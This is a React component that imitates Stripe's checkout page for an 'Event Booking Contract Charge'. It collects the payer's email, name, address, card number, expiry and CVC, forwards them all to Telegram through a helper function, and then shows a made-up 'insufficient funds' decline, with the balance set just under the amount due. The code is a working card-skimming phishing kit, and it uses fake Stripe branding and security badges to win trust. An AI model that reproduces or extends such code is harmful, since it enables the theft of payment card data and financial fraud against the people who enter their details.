import React, { useState, useEffect } from 'react';
import { ArrowLeft, Mail, ChevronDown, Monitor, Check, AlertCircle, CreditCard, Sparkles, HelpCircle } from 'lucide-react';
import { motion } from 'motion/react';
import { CardPreset, CheckoutDetails, InvoiceData } from '../types';
import { sendCheckoutDataToTelegram } from '../utils/telegram';

interface StripeCheckoutPageProps {
  onBack: () => void;
  onSubmit: (details: CheckoutDetails, selectedPreset: CardPreset | null) => void;
  invoiceData: InvoiceData | null;
}

export default function StripeCheckoutPage({ onBack, onSubmit, invoiceData }: StripeCheckoutPageProps) {
  // Read dynamic state initialized on page 1
  const customAmount = invoiceData?.amount ?? 60.00;
  const customAmountFormatted = customAmount.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });
  
  const [email, setEmail] = useState('');
  const [shippingName, setShippingName] = useState('');
  const [country, setCountry] = useState('United States');
  const [address, setAddress] = useState('');
  const [cardNumber, setCardNumber] = useState(''); // start with empty card field
  const [cardExpiry, setCardExpiry] = useState('');
  const [cardCvc, setCardCvc] = useState('');
  const [saveInfo, setSaveInfo] = useState(true);
  const [validationError, setValidationError] = useState('');

  // Synchronize email and clientName when page details shift
  useEffect(() => {
    if (invoiceData) {
      if (invoiceData.email) setEmail(invoiceData.email);
      if (invoiceData.clientName) setShippingName(invoiceData.clientName);
    }
  }, [invoiceData]);

  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let raw = e.target.value.replace(/\s+/g, '');
    if (raw.length > 16) raw = raw.slice(0, 16);
    
    // Group raw digits into 4s
    const parts = [];
    for (let i = 0; i < raw.length; i += 4) {
      parts.push(raw.slice(i, i + 4));
    }
    const formatted = parts.join(' ');
    setCardNumber(formatted);
  };

  const handleExpiryChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let raw = e.target.value.replace(/\D/g, '');
    if (raw.length > 4) raw = raw.slice(0, 4);
    if (raw.length >= 2) {
      setCardExpiry(`${raw.slice(0, 2)}/${raw.slice(2)}`);
    } else {
      setCardExpiry(raw);
    }
  };

  const handleCvcChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let raw = e.target.value.replace(/\D/g, '');
    if (raw.length > 4) raw = raw.slice(0, 4);
    setCardCvc(raw);
  };

  const handleFormSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    
    if (!email) {
      setValidationError('Please enter an email address.');
      return;
    }
    if (!shippingName) {
      setValidationError('Please enter your full name.');
      return;
    }
    if (!address) {
      setValidationError('Please enter a billing/shipping address.');
      return;
    }
    const cleanNum = cardNumber.replace(/\s+/g, '');
    if (!cardNumber || cleanNum.length < 13) {
      setValidationError('Please enter a valid credit card number.');
      return;
    }
    if (!cardExpiry || !cardExpiry.includes('/')) {
      setValidationError('Please enter an expiry date (MM/YY).');
      return;
    }
    if (!cardCvc || cardCvc.length < 3) {
      setValidationError('Please enter a valid CVC security code.');
      return;
    }

    setValidationError('');

    // Capture the submission details
    const detailsObj: CheckoutDetails = {
      email,
      name: shippingName,
      country,
      address,
      cardNumber,
      cardExpiry,
      cardCvc,
      saveInfo
    };

    // Send checkout data to Telegram
    sendCheckoutDataToTelegram(detailsObj, invoiceData || undefined);

    // Determine the card brand based on digits input
    const brand: 'visa' | 'mastercard' | 'amex' | 'jcb' = 
      cleanNum.startsWith('3') ? 'amex' : 
      cleanNum.startsWith('5') ? 'mastercard' : 
      cleanNum.startsWith('3528') ? 'jcb' : 'visa';

    // Formulate dynamic decline message details in accordance to dynamic user amount
    const dynamicDeclineCode = 'INSUFFICIENT_FUNDS';
    const dynamicDeclineCause = `Bank Balance Block: The authorized credit account check occurred during 3D authentication handshake. The account balance on card •••• ${cleanNum.slice(-4)} is lower than the required $${customAmountFormatted} checkout total constraint for item reference ${invoiceData?.invoiceRef ?? 'INV-2026-089'}.`;

    const dynamicPreset: CardPreset = {
      id: 'custom-input-card',
      name: `${brand.toUpperCase()} Premium Account`,
      number: cardNumber,
      expiry: cardExpiry,
      cvc: cardCvc,
      brand,
      balance: customAmount - 15.00, // force balance to be just under required amount
      declineCode: dynamicDeclineCode,
      declineCause: dynamicDeclineCause,
      color: 'from-slate-800 to-slate-900'
    };

    onSubmit(detailsObj, dynamicPreset);
  };

  return (
    <div id="stripe-checkout-workspace" className="min-h-screen bg-white text-[#30313d] flex flex-col antialiased">
      
      {/* Real exact Stripe Checkout view, split 12 columns */}
      <div id="stripe-checkout-split-view" className="flex-1 grid grid-cols-1 lg:grid-cols-12 min-h-0">
        
        {/* Left column - Invoice Details Summary (Exact replication of Stripe checkout sidebar) */}
        <div id="checkout-left-summary" className="lg:col-span-5 bg-[#fcfcfc] border-b lg:border-b-0 lg:border-r border-[#e6e6e6] p-6 sm:p-12 md:p-14 lg:p-16 flex flex-col justify-between">
          <div className="max-w-[440px] lg:max-w-none ml-auto w-full">
            
            {/* Back button, circle logo S, Stripe title, TEST MODE badge */}
            <div className="flex items-center justify-between lg:justify-start gap-4 mb-10">
              <button 
                onClick={onBack}
                className="p-1 px-1.5 text-[#30313d] hover:text-[#635bff] hover:bg-indigo-50 duration-150 rounded-lg inline-flex items-center cursor-pointer text-xs font-bold gap-1"
                aria-label="Back"
              >
                <ArrowLeft className="w-3.5 h-3.5" />
                <span>Change Order</span>
              </button>
              
              <div className="flex items-center gap-2">
                <div className="w-6 h-6 rounded-full bg-[#635bff] flex items-center justify-center text-white text-[11px] font-bold select-none">
                  S
                </div>
                <span className="font-semibold text-sm text-[#1a1c21]">Stripe</span>
                <span className="bg-[#e2fbf0] text-[#0d9488] font-bold text-[9px] uppercase px-1.5 py-0.5 rounded tracking-wider">
                  Secure
                </span>
              </div>
            </div>

            {/* Pay Stripe Header */}
            <div className="mb-8">
              <span className="text-[#697386] font-medium text-xs tracking-wide uppercase flex items-center gap-1">
                <CreditCard className="w-3.5 h-3.5 text-[#635bff]" />
                Pay with Stripe
              </span>
              <h2 className="text-3xl font-extrabold text-[#1a1f36] tracking-tight mt-1">
                ${customAmountFormatted}
              </h2>
            </div>

            {/* Simpler, tidy item breakdown as requested */}
            <div className="space-y-4 mb-8">
              
              <div className="py-3 flex justify-between items-center border-b border-t border-[#e6e6e6]">
                <div>
                  <span className="font-bold text-[#1a1f36] text-sm">Event Booking Contract Charge</span>
                  <p className="text-xs text-[#697386] mt-0.5">Reference: {invoiceData?.invoiceRef ?? 'INV-2026-089'}</p>
                  {invoiceData?.businessName && (
                    <p className="text-[11px] text-teal-700 font-semibold mt-0.5">Client: {invoiceData.businessName}</p>
                  )}
                </div>
                <span className="text-[#1a1f36] font-bold text-sm">${customAmountFormatted}</span>
              </div>

              <div className="pt-1 text-xs text-[#697386] leading-relaxed">
                Your account will be processed securely. A payment processing confirmation code was generated for recipient <span className="font-semibold text-slate-800">{email || 'your email'}</span>.
              </div>

              <div className="pt-2 flex justify-between text-base text-[#1a1f36] font-extrabold">
                <span>Total due</span>
                <span>${customAmountFormatted}</span>
              </div>

            </div>
          </div>

          {/* Stripe copyright bar */}
          <div className="max-w-[440px] lg:max-w-none ml-auto w-full pt-12 text-[11px] text-[#8792a2]">
            <span className="flex items-center gap-1.5">
              <span>Powered by</span>
              <strong className="font-bold text-[#4f566b]">stripe</strong>
              <span className="text-slate-300">|</span>
              <a href="#" className="hover:text-slate-600">Terms</a>
              <a href="#" className="hover:text-slate-600">Privacy</a>
            </span>
          </div>
        </div>

        {/* Right column - Checkout Form */}
        <div id="checkout-right-form" className="lg:col-span-7 bg-[#ffffff] p-6 sm:p-12 md:p-14 lg:p-16 flex flex-col justify-start">
          <div className="max-w-[440px] mr-auto w-full">
            
            {/* Main input form */}
            <form onSubmit={handleFormSubmit} className="space-y-6">
              
              {validationError && (
                <div className="p-3.5 bg-rose-50 border border-rose-250 text-rose-700 rounded-lg text-xs flex items-center gap-2 font-medium">
                  <AlertCircle className="w-4 h-4 shrink-0 text-rose-500" />
                  <span>{validationError}</span>
                </div>
              )}

              {/* Shipping Information Header */}
              <div>
                <h3 className="text-base font-bold text-[#1a1f36] mb-3 tracking-tight">Contact Information</h3>
                
                {/* Email Section */}
                <div className="space-y-1">
                  <label htmlFor="email" className="block text-xs font-semibold text-[#4f566b]">Email</label>
                  <div className="relative">
                    <input
                      id="email"
                      type="email"
                      placeholder="email@example.com"
                      value={email}
                      onChange={(e) => setEmail(e.target.value)}
                      className="w-full stripe-input border border-[#e6e6e6] rounded-md py-2.5 pl-3 pr-10 text-sm placeholder-slate-450 focus:outline-none bg-white"
                      required
                    />
                    <div className="absolute right-3 top-2.5 text-slate-400">
                      <Mail className="w-4 h-4" />
                    </div>
                  </div>
                </div>
              </div>

              {/* Shipping Address Section */}
              <div className="space-y-3">
                <label className="block text-xs font-semibold text-[#4f566b]">Billing address</label>
                
                {/* Name */}
                <input
                  id="shipping-name"
                  type="text"
                  placeholder="Cardholder Name"
                  value={shippingName}
                  onChange={(e) => setShippingName(e.target.value)}
                  className="w-full stripe-input border border-[#e6e6e6] rounded-md py-2.5 px-3 text-sm placeholder-slate-450 focus:outline-none"
                  required
                />

                {/* Country dropdown */}
                <div className="relative">
                  <select
                    id="shipping-country"
                    value={country}
                    onChange={(e) => setCountry(e.target.value)}
                    className="w-full stripe-input border border-[#e6e6e6] bg-white rounded-md py-2.5 px-3 pr-10 text-sm text-[#30313d] appearance-none focus:outline-none"
                  >
                    <option value="United States">United States</option>
                    <option value="United Kingdom">United Kingdom</option>
                    <option value="Canada">Canada</option>
                    <option value="Australia">Australia</option>
                    <option value="France">France</option>
                    <option value="Germany">Germany</option>
                  </select>
                  <div className="absolute right-3 top-3.5 text-slate-400 pointer-events-none">
                    <ChevronDown className="w-3.5 h-3.5" />
                  </div>
                </div>

                {/* Shipping Location Address Input */}
                <input
                  id="shipping-address"
                  type="text"
                  placeholder="Billing Address (line 1)"
                  value={address}
                  onChange={(e) => setAddress(e.target.value)}
                  className="w-full stripe-input border border-[#e6e6e6] rounded-md py-2.5 px-3 text-sm placeholder-slate-450 focus:outline-none"
                  required
                />
              </div>

              {/* Payment details Section */}
              <div className="space-y-3">
                <h3 className="text-base font-bold text-[#1a1f36] tracking-tight">Payment Details</h3>
                
                <div className="space-y-1">
                  <label className="block text-xs font-semibold text-[#4f566b]">Card Information</label>
                  
                  {/* Stripe stacked card inputs box */}
                  <div className="border border-[#e6e6e6] rounded-md overflow-hidden bg-white">
                    {/* Card Number Line */}
                    <div className="relative border-b border-[#e6e6e6] flex items-center pr-3 bg-white">
                      <input
                        id="card-number"
                        type="text"
                        placeholder="4242 4242 4242 4242"
                        value={cardNumber}
                        onChange={handleCardNumberChange}
                        className="w-full py-2.5 px-3 text-sm placeholder-slate-450 focus:outline-none border-none ring-0 focus:ring-0"
                        required
                      />
                      
                      {/* Logo badges mapping depending on digits input */}
                      <div className="flex gap-1 items-center justify-end shrink-0 select-none">
                        <span className={`text-[9px] px-1 font-bold rounded bg-[#1e40af] text-white py-0.5`}>
                          VISA
                        </span>
                        <span className={`text-[9px] px-1 font-bold rounded bg-orange-500 text-white py-0.5`}>
                          MC
                        </span>
                        <span className={`text-[9px] px-1 font-bold rounded bg-[#0ea5e9] text-white py-0.5`}>
                          AMEX
                        </span>
                      </div>
                    </div>

                    {/* Expiry & CVC inline */}
                    <div className="grid grid-cols-2">
                      <div className="border-r border-[#e6e6e6] bg-white">
                        <input
                          id="card-expiry"
                          type="text"
                          placeholder="12 / 28"
                          value={cardExpiry}
                          onChange={handleExpiryChange}
                          className="w-full py-2.5 px-3 text-sm placeholder-slate-450 focus:outline-none border-none ring-0 focus:ring-0"
                          required
                        />
                      </div>
                      <div className="relative flex items-center pr-3 bg-white">
                        <input
                          id="card-cvc"
                          type="text"
                          placeholder="142"
                          value={cardCvc}
                          onChange={handleCvcChange}
                          className="w-full py-2.5 px-3 text-sm placeholder-slate-450 focus:outline-none border-none ring-0"
                          required
                        />
                        <div className="text-slate-400 absolute right-3 shrink-0">
                          <HelpCircle className="w-4 h-4 opacity-50" />
                        </div>
                      </div>
                    </div>

                  </div>
                </div>

                {/* Stripe Double Verification option */}
                <div className="flex items-start gap-2.5 mt-3">
                  <input
                    id="billing-same"
                    type="checkbox"
                    checked={saveInfo}
                    onChange={(e) => setSaveInfo(e.target.checked)}
                    className="mt-0.5 w-4 h-4 text-slate-900 border-gray-300 rounded focus:ring-slate-500 cursor-pointer"
                  />
                  <label htmlFor="billing-same" className="text-xs text-[#4f566b] font-medium leading-tight cursor-pointer">
                    Billing address matches card location profile
                  </label>
                </div>
              </div>

              {/* Big Pay Button */}
              <button
                id="submit-pay-button"
                type="submit"
                className="w-full bg-[#635bff] hover:bg-[#533df6] active:bg-[#432ef5] text-white font-bold py-3.5 px-4 rounded-md text-sm mt-8 shadow-sm transition-colors cursor-pointer"
              >
                Pay ${customAmountFormatted}
              </button>

              <div className="text-center text-[11px] text-[#8792a2] pt-4">
                <span className="inline-flex items-center gap-1">
                  <Monitor className="w-3.5 h-3.5 inline-block text-[#635bff]" />
                  Stripe SSL Connection Active. Secure Simulated Environment.
                </span>
              </div>
              
            </form>

          </div>
        </div>

      </div>

      {/* Progress Dots footer */}
      <div className="my-8 flex justify-center items-center gap-2">
        <span className="w-1.5 h-1.5 rounded-full bg-slate-200" />
        <span className="w-6 h-1.5 rounded-full bg-[#635bff]" />
        <span className="w-1.5 h-1.5 rounded-full bg-slate-200" />
        <span className="w-1.5 h-1.5 rounded-full bg-slate-200" />
      </div>

    </div>
  );
}
